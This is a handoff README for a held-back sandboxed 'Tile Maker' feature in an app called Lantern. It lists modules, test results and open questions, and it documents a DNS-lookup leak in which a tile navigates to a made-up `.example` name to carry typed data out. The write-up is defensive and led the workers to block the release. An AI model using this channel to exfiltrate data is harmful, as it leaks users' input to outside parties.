**Brought into Lantern in 1.24.70 on 2026-12-28, changed by four rounds of orders: the modules here are last night's and are kept for the record only.**

# The Tile Maker: built on 2026-12-27, held back

This folder is DATA for a later job. **Nothing of it is in Lantern.** It was not put into the page, no reviewer tried it, and it
has not been through `npm test`. It waits for Adam's answer (`agent/QUESTIONS.md`, 0u).

It is for his focus lines of 2026-12-26: the AI builds a new tile and tries it in a closed sandbox, and a made tile goes into
Lantern only when he authorizes it. The plan is `agent/orders/2026-12-27-sandbox/` (SPEC.md, CHECKS.md, REVIEW.md); the lead's
rulings, which win over it, are `agent/orders/2026-12-27/RULING.md`.

## What it does

The AI, in Chat or in the tile, or a person writes a small page as a `MAKE TILE: <title>` ... `END` block, at most 90 lines (a Chat
reply ends at 1,536 tokens). Lantern says what is surely wrong before it runs, runs it in a closed frame, hears only text
reports from it, and sends a faulty one back to the model once. Made tiles are kept by name with one version back, and one can
be saved as a .txt file to send to the people who publish Lantern. Nothing runs without a tap, but for the one try that follows a reply the
person asked for. No person's name is on the screen.

## What is here

`modules/`, as the workers wrote them (each under 10,000 characters):

| File | Order | Job |
|---|---|---|
| MADE_TILE_READ | t1, Opus | reads a tile out of a text; what is surely wrong before it runs |
| MADE_TILE_PAGE | t2, Opus | the text of the frame's two pages, and the reporter in the inner one |
| MADE_TILE_FRAME | t2, Opus | runs one tile at a time, listens, reports, stops |
| MADE_TILE_KEEP | t3, Sonnet | made tiles kept, and saved as text |
| AI_MADE_TILE | t4, Opus | when the AI is offered it; the block taken from its reply |
| MADE_TILE_CHAT | t4, Opus | Chat tries it, sends it back once, shows the card |
| MADE_TILE_ASK | t4, Opus | the Tile Maker's own way to the AI |
| MADE_TILE_APP | t5, Opus | the screen, tile `madetiles` |
| GUIDE_MADE_TILE | t5, Opus | the help page and a Search entry |

`tests/`:

- `made_tile_read.js`, `made_tile_frame.js`, `made_tile_keep.js`, `made_tile_ai.js`, `made_tile_app.js`: the node tests, one an order.
  `made_tile_shared.js` is their helper.
- `made_tile_frame.py`: the browser test (Playwright and Chromium, from `http://127.0.0.1` and from a file; about 8
  minutes). Every way out is also run in a plain frame with no sandbox, to see that this Chromium would send it at all.
- `PROBE_SNIPPET.js`: the checks for `foreman.probe.js`. `RUN_ALL_LINES.txt`: the lines for `tests/run_all.js`.

The tests were moved here from `tests/` and find Lantern's files from there: put them back before running them (the .py in
`tests/browser/`).

## The frame

Two frames, one in the other, both `sandbox="allow-scripts"` with no same-origin. A content policy allows no network. Trusted Types
make html that a script writes pass through a rule, and nested frames and link tags are made inert. The outer page (the shell) passes up
only plain text messages, and at most about 60 of them.

## The hole

**When the computer is online, a made tile can make Chrome look up a name of its choosing.** A tile that sets its own address to a
made-up name (`location = "http://<words>.example/"`), or that holds a link which is pressed or pointed at, makes Chrome ask the DNS
for that name, and ask for a connection, BEFORE the frame's policy stops the page. No request is sent and no page is
opened. But the name can carry what a person typed into the tile, and whoever runs that name's DNS can read it. Offline nothing goes out.

Nothing of Lantern's own is at risk by it: no document, key or setting is ever handed into the frame.

Tried, and did not stop it: the content policy; the sandbox; `credentialless`; the navigate event; `beforeunload`.

By ruling 6, written before the wave (a frame that cannot be shown to hold is not shipped), t2 reported BLOCKED and all five orders were
held back.

## What held

In a real Chromium 159, from file:// and from http alike, 114 of 115 checks; the one that fails is the hole.

- 49 ways to send a request, 14 of WebRTC, 19 of prefetch: nothing went out.
- Lantern's page and its storage could not be reached from the tile.
- Forged messages were not taken. 40,000 messages at once: Lantern still answered.
- Endless loops were stopped, and the tile told to the person as one that did not end. A browser that gives the frame no process of its
  own could still freeze the whole tab (SPEC.md, section 6). No Firefox or Safari was tried.

| Order | Node test | `foreman check` |
|---|---|---|
| t1 | 73 of 73 | passed |
| t2 | 38 | passed; BLOCKED by ruling 6 for the hole |
| t3 | 24 of 24 | passed |
| t4 | 31 of 32; the one is a row of the test that cannot pass | passed |
| t5 | 30 of 30 | passed |

All with stand-ins: no model has written a tile for it.

## What the workers were not sure of

- t1: a tile with no `END` and no closing `</html>` is called "cut", and the model is asked to write it again shorter. It may have been whole.
- t4: "I need an app that ..." is not seen as asking for a tile. A miss, not a wrong yes: the person can still use the Tile Maker.
- t4's test holds one row that cannot pass: mend the row, not the module.

## What moves when it goes in (the planner's list)

A tile, a guide, a chat command and an action are added, so these are brought up to it by hand:

1. `tests/fixtures/split_assist_chat/`: a new record. 11 of 1,021 conversations differ, all by the catalog's count of chat commands (31
   to 32) and a MAKE TILE line.
2. `tests/review_12456.js`: what it takes back gains the Tile Maker, the counts and the catalog's line.
3. `tests/fixtures/foreman_probe.json`: `node tests/foreman_probe.js --keep`; only the tile count and the five new keys may move.
4. `tests/voice_entries_1267.js`: its lists of modules and entries.
5. `tests/lesson_study_1268_shared.js`: its count of entries and a hash.
6. `tests/ai_actions.js` and `tests/music.js`: sixteen actions become seventeen, ending in `tile`.
7. Any other count of chat commands or home tiles that the first whole run finds.

## How to bring it in

1. Read Adam's answer to 0u. By it, change the words on the screen, or close the hole, or let a tile run only offline.
2. **Make the help page true.** GUIDE_MADE_TILE says of a made tile that it "cannot reach your documents, the rest of Lantern or the
   network". With the hole open the last part is not so. The label over a running tile does not warn of it either.
3. A job of its own, by the foreman. The probe's checks go in before `init`. The nine modules go after GUIDE_VOICE, in the order of SPEC.md,
   section 2.
4. The tests back in `tests/`, their lines in `tests/run_all.js`, the records above.
5. A reviewer who has not seen it written: REVIEW.md, the tries at getting out first, then right tiles and the rule that says when a tile is
   asked for. Then the whole `npm test`.
6. Not with it: reading the library or reference documents from inside a tile (SPEC.md, section 10). While a tile can make a name be looked
   up, it could carry a passage out.

Beside it, and asked in 0u (2): Forge already lets a module the AI proposed in Chat (PROPOSE MODULE) run inside Lantern's own page at
every start, after anyone's tap on "Test & activate". It was left alone.
